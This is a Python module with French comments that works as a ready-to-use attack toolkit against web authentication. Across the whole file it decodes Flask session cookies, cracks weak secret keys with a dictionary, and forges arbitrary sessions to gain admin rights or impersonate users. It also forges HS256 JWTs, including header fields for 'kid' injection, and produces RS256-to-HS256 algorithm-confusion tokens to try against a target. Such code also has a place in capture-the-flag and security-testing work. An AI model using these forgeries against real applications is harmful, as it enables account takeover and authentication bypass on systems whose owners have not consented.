"""Cookies de session Flask (signés, pas chiffrés) : décoder, casser la clé
secrète par dictionnaire, puis forger un cookie arbitraire.

Python pur -- reproduit la signature par défaut de Flask
(`itsdangerous.URLSafeTimedSerializer`, sel « cookie-session », HMAC-SHA1,
dérivation « hmac »). Aucune dépendance à Flask lui-même.

Un cookie Flask ressemble à `payload.timestamp.signature`. Le payload est
seulement SIGNÉ : tout le monde peut le lire. Si la clé secrète est faible,
on la retrouve et on peut alors se forger n'importe quelle session (passer
admin, changer d'identité...).
"""
from __future__ import annotations

import hashlib
import hmac
import json
import struct
import zlib
from base64 import urlsafe_b64decode, urlsafe_b64encode

_SALT = b"cookie-session"


def _b64d(s: str) -> bytes:
    s = s.encode() if isinstance(s, str) else s
    return urlsafe_b64decode(s + b"=" * (-len(s) % 4))


def _b64e(b: bytes) -> str:
    return urlsafe_b64encode(b).rstrip(b"=").decode()


def _derive_key(secret: bytes) -> bytes:
    # key_derivation='hmac' : clé = HMAC(secret, salt) en SHA1
    return hmac.new(secret, _SALT, hashlib.sha1).digest()


def _signature(secret: bytes, value: bytes) -> bytes:
    return hmac.new(_derive_key(secret), value, hashlib.sha1).digest()


def decode_payload(cookie: str) -> dict:
    """Lit le contenu d'un cookie de session Flask SANS la clé (il n'est pas
    chiffré). Renvoie le payload déjà déséralisé si possible."""
    cookie = cookie.strip().strip('"')
    if cookie.count(".") < 2:
        raise ValueError("ça ne ressemble pas à un cookie Flask (attendu payload.timestamp.signature)")
    payload_part = cookie.rsplit(".", 2)[0]
    compressed = payload_part.startswith(".")
    raw = _b64d(payload_part[1:] if compressed else payload_part)
    if compressed:
        raw = zlib.decompress(raw)
    try:
        data = json.loads(raw)
    except Exception:
        data = raw.decode("latin1")
    return {"payload": data, "compressé": compressed}


def _serialize_payload(payload) -> bytes:
    """Sérialise comme itsdangerous : JSON compact, et compression zlib si
    elle raccourcit (préfixe '.')."""
    raw = json.dumps(payload, separators=(",", ":"), sort_keys=True).encode()
    b64 = _b64e(raw)
    compressed = zlib.compress(raw)
    if len(compressed) < len(raw):
        return b"." + _b64e(compressed).encode()
    return b64.encode()


def _now_ts() -> bytes:
    import time
    return struct.pack(">Q", int(time.time())).lstrip(b"\x00") or b"\x00"


def sign(payload, secret: str) -> str:
    """Forge un cookie de session Flask signé avec `secret`."""
    body = _serialize_payload(payload)
    ts = _b64e(_now_ts()).encode()
    value = body + b"." + ts
    sig = _b64e(_signature(secret.encode(), value))
    return value.decode() + "." + sig


def verify(cookie: str, secret: str) -> bool:
    cookie = cookie.strip().strip('"')
    try:
        value, sig = cookie.rsplit(".", 1)
    except ValueError:
        return False
    expected = _signature(secret.encode(), value.encode())
    try:
        got = _b64d(sig)
    except Exception:
        return False
    return hmac.compare_digest(expected, got)


def crack(cookie: str, words: list[str]) -> dict:
    """Essaie chaque mot comme clé secrète jusqu'à ce que la signature du
    cookie soit valide."""
    cookie = cookie.strip().strip('"')
    try:
        value, _sig = cookie.rsplit(".", 1)
    except ValueError:
        return {"found": False, "error": "cookie mal formé"}
    tested = 0
    for w in words:
        tested += 1
        if verify(cookie, w):
            try:
                payload = decode_payload(cookie)["payload"]
            except Exception:
                payload = None
            return {"found": True, "secret": w, "essais": tested, "payload": payload,
                    "verdict": f"Clé secrète trouvée : « {w} ». Tu peux forger n'importe quel cookie."}
    return {"found": False, "essais": tested,
            "verdict": f"Aucune des {tested} clés testées ne valide ce cookie. Essaie une vraie "
                       "wordlist (rockyou), ou une liste de clés Flask connues."}


# ── JWT : confusion d'algorithme et forge HS256 ─────────────────────────
def _jwt_b64(obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode() if not isinstance(obj, (bytes, str)) else (
        obj.encode() if isinstance(obj, str) else obj)
    return urlsafe_b64encode(raw).rstrip(b"=").decode()


def jwt_sign_hs256(payload: dict, secret: bytes, extra_header: dict | None = None) -> str:
    """Forge un JWT signé en HS256 avec `secret` (octets). `extra_header`
    ajoute/écrase des champs d'en-tête (ex: kid pour une injection)."""
    header = {"alg": "HS256", "typ": "JWT"}
    if extra_header:
        header.update(extra_header)
    signing_input = f"{_jwt_b64(header)}.{_jwt_b64(payload)}".encode()
    sig = hmac.new(secret, signing_input, hashlib.sha256).digest()
    return signing_input.decode() + "." + _b64e(sig)


def jwt_confusion_rs_to_hs(payload: dict, public_key_pem: str) -> dict:
    """Confusion d'algorithme RS256 -> HS256 : le serveur vérifie en RS256
    avec sa clé PUBLIQUE ; si on lui envoie un token HS256 signé avec cette
    même clé publique (que tout le monde connaît), une implémentation naïve
    l'accepte. Comme les bibliothèques passent la clé différemment, on
    renvoie plusieurs variantes à essayer."""
    pem = public_key_pem.strip()
    variants = {
        "pem_avec_saut_final": (pem + "\n").encode(),
        "pem_sans_saut_final": pem.encode(),
        "pem_avec_crlf": (pem.replace("\n", "\r\n") + "\r\n").encode(),
    }
    tokens = {name: jwt_sign_hs256(payload, secret) for name, secret in variants.items()}
    return {
        "verdict": "Plusieurs variantes selon la façon dont la cible charge sa clé publique : "
                   "essaie-les dans l'ordre. La plus courante est « pem_avec_saut_final ».",
        "tokens": tokens,
    }
